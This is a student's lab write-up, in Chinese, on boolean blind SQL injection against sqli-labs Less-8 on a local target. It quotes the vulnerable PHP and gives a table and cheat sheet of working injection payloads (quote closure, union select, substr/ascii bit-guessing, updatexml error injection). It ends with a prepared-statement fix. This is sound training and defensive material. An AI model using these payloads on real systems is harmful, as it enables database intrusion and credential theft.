# sqli-labs Less-8 Writeup

- 日期：2026-12-22
- 环境：Kali Linux 2026.3 · Apache · PHP 8.4 · MariaDB 11.8.8 · sqli-labs
- 类型：单引号字符型布尔盲注（无列回显、无报错回显）
- 状态：已完成

## 1. 一句话结论

和less-5几乎一样，只是把else的print注释掉了，但本质是一样的，不注释也显示不出来报错。

## 2. 源码定位

页面接收：`GET /sqli-labs/Less-8/?id=____`

关键代码：

```php
16  error_reporting(0);
20  $id=$_GET['id'];
29  $sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
30  $result=mysqli_query($GLOBALS["___mysqli_ston"], $sql);
31  $row = mysqli_fetch_array($result);
33  if($row) {
36      echo 'You are in...........';
40  } else {
45      //print_r(mysql_error());
47      echo "</br></font>";
```

我的理解：

- 和之前差异不大，只是把 45 行的报错打印注释掉了；但本质没变——第 29 行仍把 `$id` 原样拼进单引号字符串，第 30 行执行 SQL，第 33 行只判断 `$row` 有没有行，有就只 echo 固定的 `You are in...........`，不打印任何列值，所以只能靠真假两态做布尔盲注。

## 3. 复现步骤

> 本关页面表现和 Less-5 一样分三种：
> - `You are in...........`（200）= 查询有行
> - 200 完整空白页（底部图片在）= 查询 0 行
> - 只剩 Welcome、底部图片消失 = 500 断页，PHP 抛异常中止
>
> 「参数」列只写 `id=` 后面的内容。以下均已实测。

| # | 目的 | 参数 | 页面回显 | 说明了什么 |
|---|---|---|---|---|
| 1 | 正常访问 | `1` | You are in........... | 页面正常；有结果只显示固定句子，不打印列 |
| 2 | 单引号 | `1'` | 500 断页 | 单引号闭合字符串后，尾巴 `' LIMIT 0,1` 多出未配对引号 → 语法错误，mysqli 抛异常中止 |
| 3 | 闭合 + 注释尾巴 | `1' --+` | You are in........... | 本关闭合符号是 `'`；`--+` 注释掉尾巴 `' LIMIT 0,1`，语法恢复 |
| 4 | 恒真条件 | `1' and 1=1 --+` | You are in........... | 条件为真，返回 id=1 一行 |
| 5 | 恒假条件 | `1' and 1=2 --+` | 200 完整空白（底部图片在） | 条件为假，返回 0 行；页面完整，不是报错 |
| 6 | 数结果列数 | `1' order by 3 --+` | You are in........... | 有第 3 列，正常 |
| 7 | 数结果列数 | `1' order by 4 --+` | 500 断页 | 没有第 4 列 → 结果共 3 列 |
| 8 | union 验证 | `-1' union select 1,2,3 --+` | You are in........... | union 执行成功、有行，但页面不打印 1,2,3 |
| 9 | 试查库名 | `-1' union select 1,database(),3 --+` | You are in........... | 库名查到了也看不见 → 不能靠 union 回显拿数据 |
| 10 | 猜库名第 1 位（对） | `1' and substr(database(),1,1)='s' --+` | You are in........... | 比较成立 → 有行；库名第 1 个字符是 `s`，泄露一位 |
| 11 | 猜库名第 1 位（错） | `1' and substr(database(),1,1)='x' --+` | 200 完整空白 | 比较不成立 → 0 行；真/假两态可区分，盲注成立 |
| 12 | 猜库名长度 | `1' and length(database())=8 --+` | You are in........... | 库名长 8 个字符（`security`） |
| 13 | 尝试报错注入 updatexml | `1' and updatexml(1,concat(0x7e,database()),1) --+` | 500 断页 | XPath 报错触发 mysqli 抛 `mysqli_sql_exception`，异常被 PHP 终止，报错文本不输出 → 报错注入不可用 |
| 14 | 尝试报错注入 extractvalue | `1' and extractvalue(1,concat(0x7e,database())) --+` | 500 断页 | 同上，同样走不通 |
| 15 | 脚本跑库名 | 见附录 `Less-8-blind.py` | `security` | 布尔盲注脚本逐位问出，耗时 2.1 秒 |
| 16 | 脚本跑表名 | 同上 | `emails,uagents,referers,users` | 与 Less-1/5 结果一致 |
| 17 | 脚本跑列名 | 同上 | `id,username,password` | 与 Less-1/5 结果一致 |
| 18 | 脚本拖账号密码 | 同上 | 13 组 `用户名:密码` | 与 Less-1 联合查询结果一致 |

## 4. 原理解释

1. 对比 Less-5：这关的模板、闭合符号和页面回显分别是什么？`1`、`1'`、`1' --+` 的结果说明什么？为什么这关不会出现 Less-4、Less-6 那种 `1'` 假阳性？
   答：模板是单引号 `id='$id'`，和 Less-5 一样，闭合符号是 `'`，再用 `--+` 注释尾巴。`1` 正常返回 `You are in`；`1'` 使 SQL 变成 `id='1'' LIMIT 0,1`，尾部 `' LIMIT 0,1` 是未闭合字符串，语法错误 → 500 断页；`1' --+` 把残余的 `' LIMIT 0,1` 注释掉，语法恢复 → `You are in`。本关不会出现 Less-4/6 的 `1'` 假阳性：那两关第 28 行先用双引号把输入包成字符串（`id=("1'")` / `id="1'"`），`'` 只是字符串里的普通字符，MySQL 拿字符串和数字列比较时隐式转换、取开头的 1，才误中；本关输入直接落在单引号的字符串里，`1'` 一进去就破坏语法，根本执行不到比较，也不会回显 `You are in`。
2. `1'` 是 500 断页，`1' and 1=2 --+` 却是 200 的完整空白页（底部图片还在）。两者都看不到 `You are in`，从源码和 MySQL 执行过程说清它们分别发生了什么。
   答：`1'` 拼出的 SQL 不合法，第 30 行 `mysqli_query` 执行时 MySQL 报语法错误，PHP 8.4 的 mysqli 默认抛出 `mysqli_sql_exception`，异常无人捕获，脚本中止，后面的取行和 HTML 输出都没走到，所以只剩前半页、底部图片消失（500 断页）。`1' and 1=2 --+` 是合法 SQL，MySQL 正常执行，只是 WHERE 恒假返回 0 行；第 31 行 `mysqli_fetch_array` 取不到行返回 null，第 33 行 `if($row)` 为假走 else 分支，页面剩余 HTML 正常输出完，所以是 200 完整空白页（底部图片在）。一个是 SQL 语法错误直接中止，一个是正常查完但没数据。
3. 本关 else 分支里的报错打印已被注释掉（源码第 45 行 `//print_r(mysql_error())`）。和 Less-5 相比，这个改动会影响盲注吗？为什么？
   答：没有影响。盲注只依赖两种页面状态——有行时出现 `You are in...........`、0 行时是 200 完整空白页，不依赖报错文本。Less-5 第 44 行虽然没注释，实际也从未显示过报错：第 16 行 `error_reporting(0)` 关了错误显示，且第 30 行出错时 mysqli 默认抛异常中止，第 44 行走不到。本关注释掉第 45 行对盲注无影响；对报错注入在当前 PHP 8.4 环境也无影响（异常先中止，到不了第 45 行），但注释本身是开发者主动堵掉报错回显通道，换到不抛异常的旧环境就会真正让报错注入失效。
4. `-1' union select 1,2,3 --+` 页面也出现 `You are in...........`，能说明已经拿到 1、2、3 吗？为什么本关仍然只能靠盲注？脚本里的真/假判据是从哪来的？
   答：不能说明拿到 1、2、3。`You are in` 只说明 `$row` 非空，也就是整条 SQL 合法且结果集至少有一行：`-1'` 让原查询返回 0 行，`union select 1,2,3` 补出一行，所以触发第 36 行 `echo 'You are in...........'`。它能证明 union 执行成功、列数是 3 列，但页面只 echo 这句固定文字，不打印列值，1、2、3 仍然看不到，因此本关只能靠盲注。脚本判据来自 `cond()` 第 27 行 `return "You are in" in html`：每次发 `1' and (expr) --+`，响应页面出现 `You are in` 就代表条件为真，出现 200 完整空白就代表条件为假。
5. 从 Less-5 的脚本到 `Less-8-blind.py`，实际只改了什么？为什么 `cond()`、`char_at()`、`dump()` 可以一字不动？
   答：实际只改了第 19 行 `BASE` 从 `Less-5` 换成 `Less-8`（外加顶部说明注释）。两关的模板都是单引号 `id='$id'`，闭合都是 `'` + `--+`，真假判据都是页面有无 `You are in`，后台数据库也相同，所以 `cond()` 里拼的 `1' and (expr) --+` 完全通用；`length_of()`、`char_at()`、`dump()` 只是在 `cond()` 之上做二分和循环，不依赖具体关卡，因此一行不用动。
6. 为什么 `updatexml`、`extractvalue` 在 Less-8（和 Less-5）都是 500 断页？如果想让报错文本显示出来，需要改哪里？这对防御有什么启示？
   答：`updatexml`/`extractvalue` 的 payload 本身是合法 SQL，MySQL 能完成语法解析并开始执行 WHERE 条件中的函数；只是第二个参数传入 `~库名` 后不是合法 XPath，运行时报 XPATH 语法错误。这与 `1'` 在第 29 行解析阶段就报语法错误不同，但两者都会触发第 30 行 `mysqli_query` 抛出 `mysqli_sql_exception`，PHP 8.4 默认严格模式直接 500 中断，后面的取行和 HTML 输出都走不到，所以都是只剩 Welcome 的 500 断页。
   <br>本关看不到报错文本的原因有多层：第 30 行抛异常直接中止（主因），第 45 行被注释，且原来调用的 `mysql_error()` 在 PHP 8 已不存在（应使用 `mysqli_error($GLOBALS["___mysqli_ston"])`）；第 16 行 `error_reporting(0)` 只是关闭 PHP 自身错误显示，不阻止 `echo`/`print_r` 主动输出。
   <br>若要让报错文本显示：1）在查询前加 `mysqli_report(MYSQLI_REPORT_OFF);`，让第 30 行出错时返回 false 而不是抛异常；2）先判断 `$result === false`，否则 `mysqli_fetch_array(false)` 会触发 TypeError，仍然 500；3）取消第 45 行注释并改成 `echo mysqli_error($GLOBALS["___mysqli_ston"]);`；4）如还想顺带显示 PHP 自身错误，再去掉第 16 行并打开 `display_errors`。
   <br>防御启示：生产环境绝不能把 SQL/数据库报错原文返回给前端，应统一错误页、只写服务端日志；关闭 `display_errors`、隐藏内部报错细节能提高报错注入门槛，是纵深防御；关掉数据库账号的 FILE/过高权限也是限权；但根治仍是第 29 行的 SQL 参数化查询（PDO `prepare` + `?`），避免把用户输入拼进 SQL。

## 5. 漏洞根因与修复

- 根因（一句话）：第 29 行 `$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";` 把 URL 里的 `id` 原样拼进单引号字符串，补 `'` 闭合再用 `--+` 注释尾巴后可接 `and` 条件；页面虽然不回显列，但会按“有没有行”显示 `You are in` 或空白，攻击者可逐位问出数据（布尔盲注）。
- 修复：预处理思路与 Less-1、Less-5 相同，模板里的引号和 `--+` 都不需要：

```php
$id = $_GET['id'];

$pdo = new PDO('mysql:host=localhost;dbname=security;charset=utf8mb4', 'sqli', 'sqli');

$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ? LIMIT 1');
$stmt->execute([$id]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);

if ($row) {
    echo 'You are in...........';
} else {
    echo '用户不存在';
}
```

- 本关用预处理修复，和 Less-5 完全一样吗？有没有额外要注意的地方？
  我的回答：一样，没有额外注意的地方

## 6. 收获与遗留问题

- 收获：对于盲注的打印流程更加清晰
- 回看：4-6还需要后续加强理解

## 附：payload 速查

> 仅用于本地靶场 `http://localhost/sqli-labs/Less-8/`，只贴 `id=` 后面的内容。

| 用途 | payload |
|---|---|
| 判断闭合 | `1'`（500）/ `1' --+`（You are in） |
| 数结果列数 | `1' order by 3 --+`（正常）/ `1' order by 4 --+`（500） |
| 恒真 / 恒假 | `1' and 1=1 --+`（You are in）/ `1' and 1=2 --+`（200 完整空白） |
| 猜库名第 1 个字符 | `1' and substr(database(),1,1)='s' --+` |
| 猜库名长度 | `1' and length(database())=8 --+` |
| 盲注模板 | `1' and ascii(substr((<表达式>),<第几位>,1))><ASCII 中间值> --+` |
| 验证 union 被堵死 | `-1' union select 1,2,3 --+`（You are in，看不到 2/3） |
| 报错注入（不可用） | `1' and updatexml(1,concat(0x7e,database()),1) --+`（500） |
| 脚本取数 | `python3 Less-8-blind.py` |

要点备忘：
- 闭合方式：`'` + `--+`（模板 `id='$id'`，和 Less-5 完全一致）
- ⚠️ 这关的坑：① `1'` 是 500 断页，`1' and 1=2 --+` 是 200 完整空白，两种看不到 `You are in` 要分清；② union 能执行但页面不回显列值，`You are in` 不等于拿到数据；③ 第 45 行被注释且 `mysql_error()` 在 PHP 8 已移除，报错文本不可见；④ 本关没有 Less-4/6 那种 `1'` 假阳性。
- 页面判据：有 `You are in...........` = 真（有行）；200 完整空白（底部图片在）= 假（0 行）；500 断页 = SQL 异常中止。
